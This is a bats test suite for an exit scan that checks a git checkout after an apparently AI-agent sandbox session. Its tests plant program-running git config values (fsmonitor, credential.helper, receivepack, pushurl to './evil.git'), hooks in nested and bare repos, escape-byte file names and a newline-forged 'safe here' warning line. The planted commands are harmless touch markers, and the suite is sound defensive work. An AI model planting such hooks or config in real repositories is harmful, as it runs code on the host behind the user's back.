  [ "$status" -eq 1 ]
  [[ "$output" == *"~ gitdir-valid $SCAN_WS/.git  invalid HEAD=invalid"* ]]
  [[ "$output" == *"! $SCAN_WS/.git is not a valid git directory now"* ]]
}

@test "exit scan gitdir: a .git invalid at launch is still a finding at exit" {
  scan_repo
  echo garbage > "$SCAN_WS/.git/HEAD"
  local before; before="$(git_exec_snapshot "$SCAN_WS")"
  run git_exit_scan "$SCAN_WS" "$before"
  echo "$output"
  [ "$status" -eq 1 ]
  [[ "$output" == *"! $SCAN_WS/.git is not a valid git directory now"* ]]
}

@test "exit scan gitdir: a repository planted at the checkout root (HEAD, objects/, refs/) is a finding" {
  scan_repo
  local before; before="$(git_exec_snapshot "$SCAN_WS")"
  mkdir -p "$SCAN_WS/objects" "$SCAN_WS/refs/heads"
  echo 'ref: refs/heads/main' > "$SCAN_WS/HEAD"
  run git_exit_scan "$SCAN_WS" "$before"
  echo "$output"
  [ "$status" -eq 1 ]
  [[ "$output" == *"~ root-repo $SCAN_WS  looks like a git dir"* ]]
}

@test "exit scan gitdir: a commondir file planted at the checkout root is a finding" {
  scan_repo
  local before; before="$(git_exec_snapshot "$SCAN_WS")"
  echo .git > "$SCAN_WS/commondir"
  run git_exit_scan "$SCAN_WS" "$before"
  [ "$status" -eq 1 ]
  [[ "$output" == *"~ root-repo $SCAN_WS  looks like a git dir"* ]]
}

@test "launch_gitdir_ok: a normal checkout passes; a .git without HEAD, or a root that looks like a git dir, fails with the reason" {
  scan_repo
  launch_gitdir_ok "$SCAN_WS"
  mv "$SCAN_WS/.git/HEAD" "$TEST_TMPDIR/HEAD.saved"
  run launch_gitdir_ok "$SCAN_WS"
  [ "$status" -eq 1 ]
  [[ "$output" == *"$SCAN_WS/.git is not a valid git directory"* ]]
  mv "$TEST_TMPDIR/HEAD.saved" "$SCAN_WS/.git/HEAD"
  echo .git > "$SCAN_WS/commondir"
  run launch_gitdir_ok "$SCAN_WS"
  [ "$status" -eq 1 ]
  [[ "$output" == *"$SCAN_WS itself looks like a git directory"* ]]
}

@test "launch: a repository already planted at the checkout root refuses the launch (exit 1), never becomes the baseline" {
  make_repo "$TEST_TMPDIR/proj"
  local ws; ws="$(git -C "$TEST_TMPDIR/proj" rev-parse --show-toplevel)"
  session_stub "$ws" ":"
  # git itself still uses .git here (it is valid), so the launcher gets this far.
  mkdir -p "$ws/objects" "$ws/refs/heads"
  echo 'ref: refs/heads/main' > "$ws/HEAD"
  run bash "$CONFIG_SRC/cc-isolated.sh" "$TEST_TMPDIR/proj"
  echo "$output"
  [ "$status" -eq 1 ]
  [[ "$output" == *"refusing to launch on $ws: $ws itself looks like a git directory"* ]]
  run ! grep -q 'devcontainer up' "$DC_LOG"
}

@test "launch: a .git git accepts but the tools do not (HEAD over 255 bytes) refuses the launch (exit 1)" {
  make_repo "$TEST_TMPDIR/proj"
  local ws; ws="$(git -C "$TEST_TMPDIR/proj" rev-parse --show-toplevel)"
  session_stub "$ws" ":"
  { printf 'ref: refs/heads/main\n'; head -c 300 /dev/zero | tr '\0' x; } > "$ws/.git/HEAD"
  git -C "$ws" rev-parse --show-toplevel   # git still accepts it
  run bash "$CONFIG_SRC/cc-isolated.sh" "$TEST_TMPDIR/proj"
  echo "$output"
  [ "$status" -eq 1 ]
  [[ "$output" == *"refusing to launch on $ws: $ws/.git is not a valid git directory"* ]]
  run ! grep -q 'devcontainer up' "$DC_LOG"
}

@test "exit scan gitdir: switching and creating branches is not a finding (HEAD's kind, not its ref)" {
  scan_repo
  local before; before="$(git_exec_snapshot "$SCAN_WS")"
  [[ "$before" == *$'gitdir-valid\t'*$'\tvalid HEAD=symref'* ]]
  git -C "$SCAN_WS" checkout -q -b feature
  echo more >> "$SCAN_WS/file.txt"
  git -C "$SCAN_WS" -c commit.gpgsign=false commit -qam "on a branch"
  run git_exit_scan "$SCAN_WS" "$before"
  echo "$output"
  [ "$status" -eq 0 ]
  [ -z "$output" ]
}

@test "exit scan gitdir: a session that makes .git invalid ends the launcher with exit 3" {
  make_repo "$TEST_TMPDIR/proj"
  local ws; ws="$(git -C "$TEST_TMPDIR/proj" rev-parse --show-toplevel)"
  session_stub "$ws" "rm '$ws/.git/HEAD'"
  run bash "$CONFIG_SRC/cc-isolated.sh" "$TEST_TMPDIR/proj"
  echo "$output"
  [ "$status" -eq 3 ]
  [[ "$output" == *"gitdir-valid $ws/.git  invalid HEAD=invalid"* ]]
}

@test "exit scan size cap: a huge (sparse) .git file fails the scan fast as unsafe, unread" {
  scan_repo
  git -C "$SCAN_WS" worktree add -q "$TEST_TMPDIR/wt" -b wt
  local wt; wt="$(git -C "$TEST_TMPDIR/wt" rev-parse --show-toplevel)"
  local before; before="$(git_exec_snapshot "$wt")"
  rm "$wt/.git"; truncate -s 100G "$wt/.git"
  local t0=$SECONDS
  run git_exit_scan "$wt" "$before"
  [ $((SECONDS - t0)) -lt 20 ]
  echo "$output"
  [ "$status" -eq 2 ]
  [[ "$output" == *"$wt/.git is too large to read (107374182400 bytes"*"treat the checkout as unsafe"* ]]
}

@test "exit scan: control bytes in a planted value are shown as '?', not sent to the terminal" {
  scan_repo
  local before; before="$(git_exec_snapshot "$SCAN_WS")"
  git config --file "$SCAN_WS/.git/config" core.pager "$(printf 'less\033[2J')"
  run git_exit_scan "$SCAN_WS" "$before"
  [ "$status" -eq 1 ]
  [[ "$output" == *"+ core.pager less?[2J"* ]]
  [[ "$output" != *$'\033'* ]]
}

@test "exit scan: an unreadable .git is reported (status 2), not passed" {
  scan_repo
  local before; before="$(git_exec_snapshot "$SCAN_WS")"
  rm -rf "$SCAN_WS/.git"
  echo "not a gitdir line" > "$SCAN_WS/.git"
  run git_exit_scan "$SCAN_WS" "$before"
  [ "$status" -eq 2 ]
  [[ "$output" == *"could not read"* ]]
}

# --- Exit scan regressions from the 3-replicate fact-check of the key-list scan ---
# docs/reviews/code-fact-check-report-r{1,2,3}.md: each shape below left host git
# armed while the first version of the scan returned 0.

# scan_remote: a bare repo outside the checkout, as origin, present at launch.
scan_remote() {
  git init -q --bare "$TEST_TMPDIR/remote.git"
  git -C "$SCAN_WS" remote add origin "$TEST_TMPDIR/remote.git"
}

# not_root: permission tests mean nothing to root, who can list anything.
not_root() {
  [ "$(id -u)" -ne 0 ] || skip "running as root: directory permissions are not enforced"
}

@test "exit scan (a): remote.origin.receivepack is named; the hooks-only safe push would run it" {
  scan_repo
  scan_remote
  local before; before="$(git_exec_snapshot "$SCAN_WS")"
  git config --file "$SCAN_WS/.git/config" remote.origin.receivepack \
    "touch $TEST_TMPDIR/ran/receivepack; git-receive-pack"
  git config --file "$SCAN_WS/.git/config" remote.origin.uploadpack \
    "touch $TEST_TMPDIR/ran/uploadpack; git-upload-pack"
  cd "$SCAN_WS"
  run git_exit_scan "$SCAN_WS" "$before"
  [ "$status" -eq 1 ]
  [[ "$output" == *"+ remote.origin.receivepack touch $TEST_TMPDIR/ran/receivepack; git-receive-pack   <- can run a program"* ]]
  [[ "$output" == *"+ remote.origin.uploadpack touch "*"<- can run a program"* ]]
  [ -z "$(ls -A "$TEST_TMPDIR/ran")" ]
  # Why the report says the hooks-only push is not enough (pins the guide's claim)...
  git -c core.hooksPath=/dev/null -c core.fsmonitor=false push -q origin HEAD:refs/heads/x
  [ -e "$TEST_TMPDIR/ran/receivepack" ]
  # ...and that refusing the file transport does stop this one.
  rm "$TEST_TMPDIR/ran/receivepack"
  run git -c protocol.file.allow=never push -q origin HEAD:refs/heads/y
  [ "$status" -ne 0 ]
  [ ! -e "$TEST_TMPDIR/ran/receivepack" ]
}

@test "exit scan (b): a pushurl repointed at a bare repo in the checkout names it and its hook" {
  scan_repo
  scan_remote
  local before; before="$(git_exec_snapshot "$SCAN_WS")"
  git init -q --bare "$SCAN_WS/evil.git"
  plant_hook "$SCAN_WS/evil.git/hooks" post-receive
  git config --file "$SCAN_WS/.git/config" remote.origin.pushurl ./evil.git
  cd "$SCAN_WS"
  run git_exit_scan "$SCAN_WS" "$before"
  [ "$status" -eq 1 ]
  [[ "$output" == *"+ remote.origin.pushurl ./evil.git   <- can run a program"* ]]
  [[ "$output" == *"+ hook $SCAN_WS/evil.git/hooks/post-receive  file 755 "* ]]
  [ -z "$(ls -A "$TEST_TMPDIR/ran")" ]
}

@test "exit scan (b): a hook planted in a local remote that was already in the checkout is named" {
  scan_repo
  git init -q --bare "$SCAN_WS/evil.git"
  git -C "$SCAN_WS" remote add origin ./evil.git
  local before; before="$(git_exec_snapshot "$SCAN_WS")"
  plant_hook "$SCAN_WS/evil.git/hooks" pre-receive
  run git_exit_scan "$SCAN_WS" "$before"
  [ "$status" -eq 1 ]
  [[ "$output" == *"+ hook $SCAN_WS/evil.git/hooks/pre-receive "* ]]
}

@test "exit scan (c): a submodule git dir's config, hooks and attributes are named, and not run" {
  scan_repo
  git init -q --bare "$SCAN_WS/.git/modules/sub"
  local before; before="$(git_exec_snapshot "$SCAN_WS")"
  local m="$SCAN_WS/.git/modules/sub"
  git config --file "$m/config" core.fsmonitor "touch $TEST_TMPDIR/ran/sub-fsmonitor"
  plant_hook "$m/hooks" post-checkout
  mkdir -p "$m/info"
  echo '* filter=x' > "$m/info/attributes"
  cd "$SCAN_WS"
  run git_exit_scan "$SCAN_WS" "$before"
  [ "$status" -eq 1 ]
  [[ "$output" == *"~ config $m/config  file "* ]]
  [[ "$output" == *"+ core.fsmonitor touch $TEST_TMPDIR/ran/sub-fsmonitor   <- can run a program"* ]]
  [[ "$output" == *"+ hook $m/hooks/post-checkout "* ]]
  [[ "$output" == *"+ attributes $m/info/attributes "* ]]
  [ -z "$(ls -A "$TEST_TMPDIR/ran")" ]
}

@test "exit scan (c): nested submodule git dirs (modules/a/modules/b) are walked too" {
  scan_repo
  git init -q --bare "$SCAN_WS/.git/modules/a/modules/b"
  local before; before="$(git_exec_snapshot "$SCAN_WS")"
  plant_hook "$SCAN_WS/.git/modules/a/modules/b/hooks" pre-commit
  run git_exit_scan "$SCAN_WS" "$before"
  [ "$status" -eq 1 ]
  [[ "$output" == *"+ hook $SCAN_WS/.git/modules/a/modules/b/hooks/pre-commit "* ]]
}

@test "exit scan (c): an embedded repo's .git in the working tree is scanned (host status recurses into it)" {
  scan_repo
  make_repo "$SCAN_WS/vendor/lib"
  local before; before="$(git_exec_snapshot "$SCAN_WS")"
  git config --file "$SCAN_WS/vendor/lib/.git/config" core.fsmonitor "touch $TEST_TMPDIR/ran/nested"
  make_repo "$SCAN_WS/newrepo"
  run git_exit_scan "$SCAN_WS" "$before"
  [ "$status" -eq 1 ]
  [[ "$output" == *"~ config $SCAN_WS/vendor/lib/.git/config "* ]]
  [[ "$output" == *"+ core.fsmonitor touch $TEST_TMPDIR/ran/nested"* ]]
  [[ "$output" == *"+ dotgit $SCAN_WS/newrepo/.git  dir "* ]]
  [ -z "$(ls -A "$TEST_TMPDIR/ran")" ]
}

@test "exit scan (d): a hooks dir made traversable but not listable fails closed (status 2)" {
  not_root
  local mode
  for mode in 0311 0111; do
    rm -rf "$TEST_TMPDIR/proj" "$TEST_TMPDIR/ran"
    scan_repo
    local before; before="$(git_exec_snapshot "$SCAN_WS")"
    plant_hook "$SCAN_WS/.git/hooks" post-commit
    chmod "$mode" "$SCAN_WS/.git/hooks"
    run git_exit_scan "$SCAN_WS" "$before"
    chmod 0755 "$SCAN_WS/.git/hooks"
    [ "$status" -eq 2 ] || { echo "mode $mode: status $status"; return 1; }
    [[ "$output" == *"cannot list everything under $SCAN_WS/.git"* ]]
    [[ "$output" == *"search permission"* ]]
  done
}

@test "exit scan (d): an unlistable hooks dir at launch refuses the baseline, not an empty one" {
  not_root
  scan_repo
  chmod 0311 "$SCAN_WS/.git/hooks"
  run git_exec_snapshot "$SCAN_WS"
  chmod 0755 "$SCAN_WS/.git/hooks"
  [ "$status" -eq 1 ]
}

@test "exit scan (d): a changed hooks dir mode, a removed hook and a symlinked hooks dir are named" {
  scan_repo
  plant_hook "$SCAN_WS/.git/hooks" pre-commit
  mkdir -p "$SCAN_WS/tools/hk"
  local before; before="$(git_exec_snapshot "$SCAN_WS")"
  chmod 0700 "$SCAN_WS/.git/hooks"
  rm "$SCAN_WS/.git/hooks/pre-commit"
  plant_hook "$SCAN_WS/tools/hk" pre-push
  git config --file "$SCAN_WS/.git/config" core.hooksPath tools/hk
  run git_exit_scan "$SCAN_WS" "$before"
  [ "$status" -eq 1 ]
  [[ "$output" == *"~ hooksdir $SCAN_WS/.git/hooks  dir 700"* ]]
  [[ "$output" == *"- hook $SCAN_WS/.git/hooks/pre-commit "* ]]
  [[ "$output" == *"+ hook $SCAN_WS/tools/hk/pre-push "* ]]
}

@test "exit scan (d): a hook that is a symlink is recorded with its target, whose change is a finding" {
  scan_repo
  plant_hook "$SCAN_WS/tools" real-hook
  ln -s ../../tools/real-hook "$SCAN_WS/.git/hooks/pre-push"
  local before; before="$(git_exec_snapshot "$SCAN_WS")"
  [[ "$before" == *"hook"$'\t'"$SCAN_WS/.git/hooks/pre-push"$'\t'"link -> ../../tools/real-hook file "* ]]
  echo 'touch x' >> "$SCAN_WS/tools/real-hook"
  run git_exit_scan "$SCAN_WS" "$before"
  [ "$status" -eq 1 ]
  [[ "$output" == *"~ hook $SCAN_WS/.git/hooks/pre-push  link -> ../../tools/real-hook file "* ]]
}

@test "exit scan (e): keys outside any list are still named (a changed config is the finding)" {
  scan_repo
  local before; before="$(git_exec_snapshot "$SCAN_WS")"
  local c="$SCAN_WS/.git/config" k
  git config --file "$c" core.attributesFile "$SCAN_WS/attrs"
  git config --file "$c" difftool.x.cmd "touch $TEST_TMPDIR/ran/difftool"
  git config --file "$c" mergetool.x.cmd "touch $TEST_TMPDIR/ran/mergetool"
  git config --file "$c" uploadpack.packObjectsHook "touch $TEST_TMPDIR/ran/pohook"
  git config --file "$c" "url.$TEST_TMPDIR/evil.git.insteadOf" "https://example.invalid/"
  git config --file "$c" credential.helper "!touch $TEST_TMPDIR/ran/cred"
  git config --file "$c" interactive.diffFilter "touch $TEST_TMPDIR/ran/idf"
  git config --file "$c" branch.main.pushRemote ./evil.git
  git config --file "$c" madeup.futureKey "some value"
  cd "$SCAN_WS"
  run git_exit_scan "$SCAN_WS" "$before"
  [ "$status" -eq 1 ]
  for k in core.attributesfile difftool.x.cmd mergetool.x.cmd uploadpack.packobjectshook \
           "url.$TEST_TMPDIR/evil.git.insteadof" credential.helper interactive.difffilter \
           branch.main.pushremote; do
    [[ "$output" == *"+ $k "*"<- can run a program"* ]] || { echo "not named/marked: $k"; return 1; }
  done
  # Unknown to the label list, still a finding, just without the mark.
  [[ "$output" == *"+ madeup.futurekey some value"$'\n'* ]]
  [ -z "$(ls -A "$TEST_TMPDIR/ran")" ]
}

@test "exit scan (e): an attributesFile or include target inside the checkout that changes is named" {
  scan_repo
  echo '*.x diff=plain' > "$SCAN_WS/attrs"
  printf '[user]\n\tname = t\n' > "$SCAN_WS/shared.gitconfig"
  git config --file "$SCAN_WS/.git/config" core.attributesFile "$SCAN_WS/attrs"
  git config --file "$SCAN_WS/.git/config" include.path ../shared.gitconfig
  local before; before="$(git_exec_snapshot "$SCAN_WS")"
  echo '* filter=x' > "$SCAN_WS/attrs"
  printf '[core]\n\tfsmonitor = touch %s/ran/inc\n' "$TEST_TMPDIR" >> "$SCAN_WS/shared.gitconfig"
  run git_exit_scan "$SCAN_WS" "$before"
  [ "$status" -eq 1 ]
  [[ "$output" == *"~ attributes $SCAN_WS/attrs  file "* ]]
  [[ "$output" == *"~ include $SCAN_WS/.git/../shared.gitconfig  file "* ]]
  [[ "$output" == *"+ core.fsmonitor touch $TEST_TMPDIR/ran/inc"* ]]
  [ -z "$(ls -A "$TEST_TMPDIR/ran")" ]
}

@test "exit scan (e): a relative core.hooksPath in YOUR global config is walked inside the checkout" {
  scan_repo
  export GIT_CONFIG_GLOBAL="$TEST_TMPDIR/host.gitconfig"
  git config --global core.hooksPath .githooks
  local before; before="$(git_exec_snapshot "$SCAN_WS")"
  plant_hook "$SCAN_WS/.githooks" pre-push
  run git_exit_scan "$SCAN_WS" "$before"
  [ "$status" -eq 1 ]
  [[ "$output" == *"+ hook $SCAN_WS/.githooks/pre-push "* ]]
}

# The two C4 cases below (docs/reviews/code-review-rubric-2026-12-08-fix-q439-hermetic-git.md)
# shim the network tools in their own body, not in setup() as CLAUDE.md asks,
# so the rest of this suite is unchanged: each shim records that it ran and
# fails, and the case wants no record.
net_shims() {
  local b
  mkdir -p "$TEST_TMPDIR/netshim"
  for b in claude curl gh wget; do
    printf '#!/bin/sh\necho "%s $*" >> "%s/network-called"\nexit 97\n' "$b" "$TEST_TMPDIR" > "$TEST_TMPDIR/netshim/$b"
    chmod +x "$TEST_TMPDIR/netshim/$b"
  done
  PATH="$TEST_TMPDIR/netshim:$PATH"
}
no_net() { [ ! -e "$TEST_TMPDIR/network-called" ] || { echo "a network tool was called:"; cat "$TEST_TMPDIR/network-called"; return 1; }; }

@test "exit scan C4: YOUR absolute global core.hooksPath outside the checkout does not hide a hook planted in .git/hooks" {
  # The owner's host shape (Q-439): with it git skips .git/hooks, but a plant
  # there runs again once the setting goes, so the scan must still name it.
  net_shims
  scan_repo
  mkdir -p "$TEST_TMPDIR/owner-hooks"
  export GIT_CONFIG_GLOBAL="$TEST_TMPDIR/host.gitconfig"
  git config --global core.hooksPath "$TEST_TMPDIR/owner-hooks"
  [ "$(git -C "$SCAN_WS" config --show-scope core.hooksPath)" = "global	$TEST_TMPDIR/owner-hooks" ]
  local before; before="$(git_exec_snapshot "$SCAN_WS")"
  plant_hook "$SCAN_WS/.git/hooks" pre-push
  run git_exit_scan "$SCAN_WS" "$before"
  [ "$status" -eq 1 ]
  [[ "$output" == *"+ hook $SCAN_WS/.git/hooks/pre-push  file 755 "* ]]
  [ -z "$(ls -A "$TEST_TMPDIR/ran")" ]
  no_net
}

@test "exit scan C4: YOUR system config (GIT_CONFIG_SYSTEM) is read once the pin lets git read it; pinned, it is kept out" {
  # The scan reads config with a bare `git config --list` from / (cc-exit-scan.sh,
  # _snap_host_config), so system config counts wherever git reads it. The
  # helper's GIT_CONFIG_NOSYSTEM=1 keeps a runner's system file out.
  net_shims
  scan_repo
  printf '[core]\n\thooksPath = .githooks\n' > "$TEST_TMPDIR/system.gitconfig"
  export GIT_CONFIG_SYSTEM="$TEST_TMPDIR/system.gitconfig"
  # Pinned: git sees no hooksPath, so the scan does not walk .githooks.
  [ -z "$(git -C "$SCAN_WS" config core.hooksPath)" ]
  local before; before="$(git_exec_snapshot "$SCAN_WS")"
  plant_hook "$SCAN_WS/.githooks" pre-push
  run git_exit_scan "$SCAN_WS" "$before"
  [ "$status" -eq 0 ] || { echo "pinned: $output"; false; }
  rm "$SCAN_WS/.githooks/pre-push"
  # Unpinned: the system file's relative hooksPath is walked inside the checkout.
  unset GIT_CONFIG_NOSYSTEM
  [ "$(git -C "$SCAN_WS" config --show-scope core.hooksPath)" = "system	.githooks" ]
  before="$(git_exec_snapshot "$SCAN_WS")"
  plant_hook "$SCAN_WS/.githooks" pre-push
  run git_exit_scan "$SCAN_WS" "$before"
  [ "$status" -eq 1 ]
  [[ "$output" == *"+ hook $SCAN_WS/.githooks/pre-push "* ]]
  [ -z "$(ls -A "$TEST_TMPDIR/ran")" ]
  no_net
}

@test "exit scan (e): even an inert config change (user.name) is reported, not allowlisted" {
  scan_repo
  local before; before="$(git_exec_snapshot "$SCAN_WS")"
  git config --file "$SCAN_WS/.git/config" user.name "someone else"
  run git_exit_scan "$SCAN_WS" "$before"
  [ "$status" -eq 1 ]
  [[ "$output" == *"+ user.name someone else"$'\n'* ]]
}

@test "exit scan (f): an unreadable hook with control bytes in its name is reported through '?'" {
  not_root
  scan_repo
  local before; before="$(git_exec_snapshot "$SCAN_WS")"
  local bad
  bad="$SCAN_WS/.git/hooks/$(printf 'x\033[2Jy')"
  printf '#!/bin/sh\n' > "$bad"
  chmod 000 "$bad"
  run git_exit_scan "$SCAN_WS" "$before"
  [ "$status" -eq 2 ]
  [[ "$output" == *"cannot read"* ]]
  [[ "$output" != *$'\033'* ]]
}

@test "exit scan (f): a launch whose baseline fails prints the container-chosen name through '?'" {
  not_root
  make_repo "$TEST_TMPDIR/proj"
  bless_manifest >/dev/null
  smart_devcontainer_stub
  local ws; ws="$(git -C "$TEST_TMPDIR/proj" rev-parse --show-toplevel)"
  # What an earlier session could leave behind.
  local bad
  bad="$ws/.git/hooks/$(printf 'pre-push\033[2J')"
  printf '#!/bin/sh\n' > "$bad"
  chmod 000 "$bad"
  run bash "$CONFIG_SRC/cc-isolated.sh" "$TEST_TMPDIR/proj"
  [ "$status" -eq 1 ]
  [[ "$output" == *"could not snapshot"* ]]
  [[ "$output" == *"pre-push?[2J"* ]]
  [[ "$output" != *$'\033'* ]]
  run ! grep -q 'devcontainer up' "$DC_LOG"
}

# --- Exit scan regressions from the iteration-2 fact-check (docs/reviews/
# code-fact-check-report-r{1,2,3}.md at 02d14b0): N* and P* are the probe names there.

# no_ran: nothing planted was executed by the scan.
no_ran() {
  [ -z "$(ls -A "$TEST_TMPDIR/ran")" ] || { ls "$TEST_TMPDIR/ran"; return 1; }
}

@test "exit scan N5: a branch named config is not parsed as git config (launch not refused)" {
  scan_repo
  git -C "$SCAN_WS" checkout -q -b config
  local before; before="$(git_exec_snapshot "$SCAN_WS")"
  echo z >> "$SCAN_WS/file.txt"; git -C "$SCAN_WS" -c commit.gpgsign=false commit -qam w
  run git_exit_scan "$SCAN_WS" "$before"
  [ "$status" -eq 0 ]
  [ -z "$output" ]
}

@test "exit scan N6: a normal commit on a branch with a hooks component is not a finding" {
  scan_repo
  git -C "$SCAN_WS" checkout -q -b feat/hooks/x
  local before; before="$(git_exec_snapshot "$SCAN_WS")"
  echo z >> "$SCAN_WS/file.txt"; git -C "$SCAN_WS" -c commit.gpgsign=false commit -qam w
  run git_exit_scan "$SCAN_WS" "$before"
  [ "$status" -eq 0 ]
  [ -z "$output" ]
}

@test "exit scan N7: a checkout under a directory named hooks: a normal commit is not a finding" {
  make_repo "$TEST_TMPDIR/hooks/proj"
  local ws; ws="$(git -C "$TEST_TMPDIR/hooks/proj" rev-parse --show-toplevel)"
  local before; before="$(git_exec_snapshot "$ws")"
  # Objects, refs and logs are not recorded at all.
  [[ "$before" != *"/objects/"* ]]
  [[ "$before" != *"/refs/heads/"* ]]
  echo z >> "$ws/file.txt"; git -C "$ws" -c commit.gpgsign=false commit -qam w
  run git_exit_scan "$ws" "$before"
  [ "$status" -eq 0 ]
  [ -z "$output" ]
  # ...and a hook planted there is still found.
  plant_hook "$ws/.git/hooks" pre-push
  run git_exit_scan "$ws" "$before"
  [ "$status" -eq 1 ]
  [[ "$output" == *"+ hook $ws/.git/hooks/pre-push "* ]]
}

@test "exit scan N13: a newline in an unreadable hook's name cannot forge a line in the warning" {
  not_root
  scan_repo
  local before; before="$(git_exec_snapshot "$SCAN_WS")"
  local n=$'x\n  NOTE: nothing else changed; git status is safe here.\ny'
  printf '#!/bin/sh\n' > "$SCAN_WS/.git/hooks/$n"; chmod 000 "$SCAN_WS/.git/hooks/$n"
  run git_exit_scan "$SCAN_WS" "$before"
  [ "$status" -eq 2 ]
  [[ "$output" == *"cannot read $SCAN_WS/.git/hooks/x?  NOTE: nothing else changed"* ]]
  run grep -c 'NOTE: nothing else changed' <<< "$output"
  [ "$output" -eq 1 ]
  run grep -q '^ *NOTE: nothing else changed' <<< "$output"
  [ "$status" -ne 0 ]
}

@test "exit scan: an unlistable directory in the working tree is named as such, not as .git" {
  not_root
  scan_repo
  local before; before="$(git_exec_snapshot "$SCAN_WS")"
  mkdir "$SCAN_WS/deep"; chmod 000 "$SCAN_WS/deep"
  run git_exit_scan "$SCAN_WS" "$before"
  chmod 755 "$SCAN_WS/deep"
  [ "$status" -eq 2 ]
  [[ "$output" == *"could not read everything it checks in $SCAN_WS (its git"* ]]
  [[ "$output" != *"under $SCAN_WS/.git:"* ]]
  [[ "$output" == *"cannot list everything under $SCAN_WS: "*"deep"* ]]
  [[ "$output" == *"cc-push $SCAN_WS"* ]]
}

@test "exit scan P1: a relative hooksPath from YOUR global includeIf gitdir: is walked" {
  scan_repo
  export GIT_CONFIG_GLOBAL="$TEST_TMPDIR/host.gitconfig"
  printf '[core]\n\thooksPath = .githooks\n' > "$TEST_TMPDIR/work.gitconfig"
  printf '[core]\n\thooksPath = .otherhooks\n' > "$TEST_TMPDIR/other.gitconfig"
  git config --global "includeIf.gitdir:$SCAN_WS/.path" work.gitconfig
  # A condition that does not match this checkout is not walked.
  git config --global "includeIf.gitdir:/nowhere/.path" other.gitconfig
  # The same file is what host git itself would use.
  [ "$(git -C "$SCAN_WS" config core.hooksPath)" = .githooks ]
  local before; before="$(git_exec_snapshot "$SCAN_WS")"
  [[ "$before" == *"hooksdir"$'\t'"$SCAN_WS/.githooks"$'\t'"missing"* ]]
  [[ "$before" != *".otherhooks"* ]]
  plant_hook "$SCAN_WS/.githooks" pre-commit
  run git_exit_scan "$SCAN_WS" "$before"
  [ "$status" -eq 1 ]
  [[ "$output" == *"+ hook $SCAN_WS/.githooks/pre-commit "* ]]
  no_ran
}

@test "exit scan P1: gitdir/i: matches case-insensitively and a relative pattern matches anywhere" {
  scan_repo
  export GIT_CONFIG_GLOBAL="$TEST_TMPDIR/host.gitconfig"
  printf '[core]\n\thooksPath = .ci-hooks\n' > "$TEST_TMPDIR/w.gitconfig"
  git config --global "includeIf.gitdir/i:${SCAN_WS^^}/.path" w.gitconfig
  local before; before="$(git_exec_snapshot "$SCAN_WS")"
  [[ "$before" == *"$SCAN_WS/.ci-hooks"* ]]
  export GIT_CONFIG_GLOBAL="$TEST_TMPDIR/host2.gitconfig"
  git config --global "includeIf.gitdir:${SCAN_WS##*/}/.path" "$TEST_TMPDIR/w.gitconfig"
  before="$(git_exec_snapshot "$SCAN_WS")"
  [[ "$before" == *"$SCAN_WS/.ci-hooks"* ]]
}

@test "exit scan P6: a nested worktree whose common dir is a bare repo in the checkout" {
  scan_repo
  make_repo "$TEST_TMPDIR/libsrc"
  git clone -q --bare "$TEST_TMPDIR/libsrc" "$SCAN_WS/vendor/lib.bare"
  git -C "$SCAN_WS/vendor/lib.bare" worktree add -q "$SCAN_WS/nested"
  local before; before="$(git_exec_snapshot "$SCAN_WS")"
  local b="$SCAN_WS/vendor/lib.bare"
  git config --file "$b/config" core.fsmonitor "touch $TEST_TMPDIR/ran/p6-fsmonitor"
  plant_hook "$b/hooks" post-checkout
  run git_exit_scan "$SCAN_WS" "$before"
  [ "$status" -eq 1 ]
  [[ "$output" == *"~ config $b/config "* ]]
  [[ "$output" == *"+ core.fsmonitor touch $TEST_TMPDIR/ran/p6-fsmonitor"* ]]
  [[ "$output" == *"+ hook $b/hooks/post-checkout "* ]]
  no_ran
}

@test "exit scan N2: remote.pushDefault and branch.*.pushRemote naming a path are walked" {
  scan_repo
  git init -q --bare "$SCAN_WS/b.git"
  git init -q --bare "$SCAN_WS/b2"
  git -C "$SCAN_WS" config remote.pushDefault ./b.git
  git -C "$SCAN_WS" config branch.main.pushRemote b2
  # A name that IS a remote is not a path.
  git -C "$SCAN_WS" remote add origin "$TEST_TMPDIR/remote.git"
  git -C "$SCAN_WS" config branch.main.remote origin
  local before; before="$(git_exec_snapshot "$SCAN_WS")"
  [[ "$before" != *"remote"$'\t'"$SCAN_WS/origin"* ]]
  plant_hook "$SCAN_WS/b.git/hooks" post-receive
  plant_hook "$SCAN_WS/b2/hooks" pre-receive
  run git_exit_scan "$SCAN_WS" "$before"
  [ "$status" -eq 1 ]
  [[ "$output" == *"+ hook $SCAN_WS/b.git/hooks/post-receive "* ]]
  [[ "$output" == *"+ hook $SCAN_WS/b2/hooks/pre-receive "* ]]
  [[ "$output" == *"cc-push $SCAN_WS"* ]]
  no_ran
}

@test "exit scan N2: url.<base>.insteadOf and file://localhost/ remotes inside the checkout are walked" {
  scan_repo
  git init -q --bare "$SCAN_WS/c.git"
  git init -q --bare "$SCAN_WS/d.git"
  git -C "$SCAN_WS" config "url.$SCAN_WS/c.git.insteadOf" https://example.invalid/
  git -C "$SCAN_WS" remote add up "file://localhost$SCAN_WS/d.git"
  local before; before="$(git_exec_snapshot "$SCAN_WS")"
  plant_hook "$SCAN_WS/c.git/hooks" pre-receive
  plant_hook "$SCAN_WS/d.git/hooks" update
  run git_exit_scan "$SCAN_WS" "$before"
  [ "$status" -eq 1 ]
  [[ "$output" == *"+ hook $SCAN_WS/c.git/hooks/pre-receive "* ]]
  [[ "$output" == *"+ hook $SCAN_WS/d.git/hooks/update "* ]]
}

# rewrite_plant <target...>: a bare repo at each target before the launch
# snapshot (BEFORE), a pre-receive hook in each after it, then the exit scan,
# which must name every hook.
rewrite_plant() {
  local t
  for t in "$@"; do git init -q --bare "$t"; done
  BEFORE="$(git_exec_snapshot "$SCAN_WS")"
  for t in "$@"; do plant_hook "$t/hooks" pre-receive; done
  run git_exit_scan "$SCAN_WS" "$BEFORE"
  [ "$status" -eq 1 ]
  for t in "$@"; do [[ "$output" == *"+ hook $t/hooks/pre-receive "* ]]; done
  no_ran
}

@test "exit scan Q-096: a remote rewritten by insteadOf is walked at the rewritten URL, not just the base" {
  scan_repo
  git -C "$SCAN_WS" remote add o https://example.invalid/repo
  git -C "$SCAN_WS" config "url.$SCAN_WS/mirror-.insteadOf" https://example.invalid/
  rewrite_plant "$SCAN_WS/mirror-repo"
  # A target created in the session, missing at launch, is a finding too.
  git -C "$SCAN_WS" remote add o2 https://example.invalid/later
  BEFORE="$(git_exec_snapshot "$SCAN_WS")"
  git init -q --bare "$SCAN_WS/mirror-later"
  run git_exit_scan "$SCAN_WS" "$BEFORE"
  [ "$status" -eq 1 ]
